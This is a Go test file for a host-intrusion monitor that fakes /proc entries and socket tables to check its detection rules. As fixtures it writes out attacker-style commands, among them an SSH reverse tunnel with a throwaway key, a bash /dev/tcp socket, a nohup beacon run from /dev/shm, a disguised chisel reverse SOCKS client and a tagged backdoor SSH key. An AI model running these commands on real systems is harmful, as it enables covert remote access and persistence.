package hostmon

import (
	"fmt"
	"os"
	"path/filepath"
	"testing"
	"time"

	"github.com/atrium-solutions/watchd/internal/alert"
	"github.com/atrium-solutions/watchd/internal/config"
)

func TestShroudCloudAgenticProcSensors(t *testing.T) {
	cfg := config.Default()
	cfg.Alert.CooldownSeconds = 0
	cfg.Alert.MinSeverity = "P2"
	cfg.Alert.Silent = true

	disp, err := alert.NewDispatcher(cfg.Alert, "host-test")
	if err != nil {
		t.Fatal(err)
	}
	defer disp.Close()

	hm := New(cfg.HostMonitor, nil, disp)
	procRoot := t.TempDir()

	writeProc := func(pid, comm, cmdline, stat string) {
		dir := filepath.Join(procRoot, pid)
		_ = os.MkdirAll(dir, 0755)
		_ = os.WriteFile(filepath.Join(dir, "comm"), []byte(comm+"\n"), 0644)
		_ = os.WriteFile(filepath.Join(dir, "cmdline"), []byte(cmdline), 0644)
		if stat != "" {
			_ = os.WriteFile(filepath.Join(dir, "stat"), []byte(stat), 0644)
		}
	}

	// HOST-09: ARTEX intent staging under /tmp
	writeProc("101", "python3", "python3\x00/tmp/i4201/run.py\x00", "")
	// Negative control for HOST-09: /tmp/i686 architecture directory must NOT fire
	writeProc("102", "tar", "tar\x00-xf\x00/tmp/i686/pkg.tar\x00", "")
	// HOST-10: SSH remote forward with throwaway key in /tmp
	writeProc("103", "ssh", "ssh\x00-fNR\x009001:127.0.0.1:22\x00-i\x00/tmp/k1\x00ops@198.51.100.5\x00", "")
	// Negative control for HOST-10: normal ssh key under /home
	writeProc("104", "ssh", "ssh\x00-R\x008080:127.0.0.1:80\x00-i\x00/home/ops/.ssh/id_ed25519\x00bastion\x00", "")
	// HOST-11: bash /dev/tcp socket
	writeProc("105", "bash", "bash\x00-c\x00echo hi > /dev/tcp/10.0.0.5/22\x00", "")
	// HOST-12: setsid nohup payload from /dev/shm
	writeProc("106", "sh", "setsid nohup python3 /dev/shm/beacon.py", "")
	// HOST-13: ssh forced password auth
	writeProc("107", "ssh", "ssh\x00-o\x00PreferredAuthentications=password\x00-o\x00PubkeyAuthentication=no\x00-o\x00NumberOfPasswordPrompts=1\x00root@10.0.0.9\x00", "")
	// HOST-14: renamed chisel reverse SOCKS client
	writeProc("108", "systemd-helper", "/tmp/helper\x00client\x00198.51.100.7:443\x00R:socks\x00", "")
	// HOST-15: crontab spawned by Azure Run Command parent (pid 200 -> 201)
	writeProc("200", "sh", "/bin/sh\x00/var/lib/waagent/run-command/download/0/script.sh\x00", "")
	writeProc("201", "crontab", "crontab\x00/tmp/c.txt\x00", "201 (crontab) S 200 200 200 0 -1")

	hm.ScanAgenticProcs(procRoot)

	// Expect exactly 7 alerts (HOST-09..15 once each; 102 and 104 must not fire)
	if got := disp.TotalCount(); got != 7 {
		t.Fatalf("expected 7 alerts (HOST-09..15), got %d", got)
	}
}

func TestShroudCloudSocketAnomalies(t *testing.T) {
	cfg := config.Default()
	cfg.Alert.CooldownSeconds = 0
	cfg.Alert.MinSeverity = "P2"
	cfg.Alert.Silent = true
	cfg.HostMonitor.InternalSprayThreshold = 3

	disp, err := alert.NewDispatcher(cfg.Alert, "host-test")
	if err != nil {
		t.Fatal(err)
	}
	defer disp.Close()

	hm := New(cfg.HostMonitor, []string{"198.51.100.99"}, disp)
	procRoot := t.TempDir()
	_ = os.MkdirAll(filepath.Join(procRoot, "net"), 0755)

	// /proc/net/tcp:
	// inode 5001: 198.51.100.10 (0A6433C6):443 (01BB) -> sshd public outbound (HOST-16)
	// inode 5002: 198.51.100.99 (636433C6):443 (01BB) -> allowlisted, must NOT fire
	// inodes 6001..6003: 10.0.0.2..4 (0200000A..0400000A):22 (0016) -> ssh internal spray >= 3 (HOST-17)
	tcpContent := `  sl  local_address rem_address   st tx_queue rx_queue tr tm->when retrnsmt   uid  timeout inode
   0: 0100000A:C350 0A6433C6:01BB 01 00000000:00000000 00:00000000 00000000     0        0 5001 1 0000000000000000 20 4 0 10 -1
   1: 0100000A:C351 636433C6:01BB 01 00000000:00000000 00:00000000 00000000     0        0 5002 1 0000000000000000 20 4 0 10 -1
   2: 0100000A:0016 146433C6:D431 01 00000000:00000000 00:00000000 00000000     0        0 5003 1 0000000000000000 20 4 0 10 -1
   2: 0100000A:C352 0200000A:0016 01 00000000:00000000 00:00000000 00000000     0        0 6001 1 0000000000000000 20 4 0 10 -1
   3: 0100000A:C353 0300000A:0016 01 00000000:00000000 00:00000000 00:00000000     0        0 6002 1 0000000000000000 20 4 0 10 -1
   4: 0100000A:C354 0400000A:0016 01 00000000:00000000 00:00000000 00:00000000     0        0 6003 1 0000000000000000 20 4 0 10 -1
`
	_ = os.WriteFile(filepath.Join(procRoot, "net", "tcp"), []byte(tcpContent), 0644)

	mkProcFDs := func(pid, comm string, inodes []string) {
		fdDir := filepath.Join(procRoot, pid, "fd")
		_ = os.MkdirAll(fdDir, 0755)
		_ = os.WriteFile(filepath.Join(procRoot, pid, "comm"), []byte(comm+"\n"), 0644)
		for i, ino := range inodes {
			_ = os.Symlink(fmt.Sprintf("socket:[%s]", ino), filepath.Join(fdDir, fmt.Sprintf("%d", i+3)))
		}
	}
	mkProcFDs("301", "sshd-session", []string{"5001", "5002", "5003"})
	mkProcFDs("302", "ssh", []string{"6001", "6002", "6003"})

	hm.ScanProcSocketAnomalies(procRoot, time.Now())

	// Expect 1 HOST-16 (5001 only; 5002 allowlisted) + 1 HOST-17 (3 distinct internal hosts on port 22)
	if got := disp.TotalCount(); got != 2 {
		t.Fatalf("expected 2 alerts (HOST-16 + HOST-17), got %d", got)
	}
}

func TestArtexKeyTagInAuthorizedKeys(t *testing.T) {
	cfg := config.Default()
	cfg.Alert.CooldownSeconds = 0
	cfg.Alert.MinSeverity = "P2"
	cfg.Alert.Silent = true

	disp, _ := alert.NewDispatcher(cfg.Alert, "host-test")
	defer disp.Close()

	hm := New(cfg.HostMonitor, nil, disp)
	tmp := t.TempDir()
	sshFile := filepath.Join(tmp, "authorized_keys")
	_ = os.WriteFile(sshFile, []byte("ssh-ed25519 AAAAC3NzaC1lZDI1NTE5AAAATEST artex-tunnel-9912\n"), 0644)

	// Must alert immediately even on initial baseline scan
	hm.ScanSSHAndPasswd([]string{sshFile}, "")
	if got := disp.TotalCount(); got != 1 {
		t.Fatalf("expected 1 HOST-06 alert for ARTEX tunnel key tag, got %d", got)
	}
}
